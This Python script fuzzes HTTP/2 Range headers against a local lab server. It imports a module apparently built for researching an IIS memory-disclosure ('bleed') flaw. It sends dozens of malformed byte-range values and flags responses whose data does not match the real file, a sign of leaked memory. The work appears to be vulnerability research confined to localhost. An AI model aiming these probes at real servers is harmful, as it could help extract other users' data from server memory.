"""Range header syntax edge cases against the lab vehicle."""
import sys
sys.path.insert(0, "/home/machine/Downloads/iis2bleed")
import iis2bleed_core as core

HOST, PORT, VEH = "127.0.0.1", 18443, "/iis2bleed/vehicle.bin"

def main():
    cli = core.H2Session(HOST, PORT, tls=True, timeout=20.0, insecure=True,
                       max_body=8 * 1024 * 1024)
    try:
        st, hdr, vehicle = cli.get(VEH)
        size = len(vehicle)
        cli.get(VEH); cli.get(VEH)
        specs = [
            f"bytes={size}-,,256-", f"bytes=,{size}-,256-", f"bytes={size}-,256-,",
            f"bytes={size}- ,256-", f"bytes={size}-\t,256-",
            f"bytes={size}-, 256- , 4096-", f"bytes=  {size}-,256-",
            f"bytes={size}-256-", f"bytes={size}-,256", f"bytes={size}-,256-,",
            "bytes=--256", "bytes=-", f"bytes={size}-,+256-",
            f"bytes={size}-,256--", f"bytes={size}-,256-4096-8192",
            f"Bytes={size}-,256-", f"bytes ={size}-,256-",
            f"bytes={size}-,256- ,", f"bytes={size}-,256-,{size}-",
            f"bytes={size}-,256-,{size+1}-", f"bytes={size}-,256-,0-{size}",
            f"bytes={size}-,256-,0-{size+1}", f"bytes={size}-,{size+1}-,256-",
            f"bytes={size+1}-,{size}-,256-", f"bytes={size}-0,{size}-,256-",
            f"bytes=0-{size},{size}-,256-", f"bytes={size}-,{size}-1,256-",
            f"bytes={size}-,1-{size},256-", f"bytes={size}-,{size}-{size},256-",
            "bytes=0-0-0,256-", "bytes=0--1,256-", "bytes=,", "bytes=",
            "bytes=0", "bytes=-0", f"bytes=-0,{size}-", "items=0-5,256-",
            f"bytes={size}-,256-;q=1", f"bytes={size}-,256-,",
        ]
        for spec in specs:
            try:
                st, hdr, body = cli.get(VEH, [("range", spec)])
            except Exception as e:
                print(f"[{spec!r}] EXC {e}")
                continue
            parts = core.parse_byte_ranges(body, hdr.get("content-type"))
            info = []
            bad = []
            for p in parts or []:
                rng, data = p.range, p.data
                if rng is None:
                    info.append(f"?({len(data)})"); bad.append("NO-RANGE"); continue
                s, e, t = rng
                info.append(f"{s}-{e}({len(data)})")
                if t != size: bad.append(f"TOTAL {t}")
                if e < s: bad.append(f"WRAPPED {s}-{e}")
                exp = vehicle[s:e+1] if s < size else b""
                if data != exp: bad.append(f"MISMATCH {s}-{e} {len(data)}!={len(exp)}")
            if parts is None:
                info.append(f"single cr={hdr.get('content-range','-')} len={len(body)}")
            flag = " <<< " + "; ".join(bad) if bad else ""
            print(f"[{spec!r}] {st} {' '.join(info)}{flag}")
    finally:
        cli.close()

main()
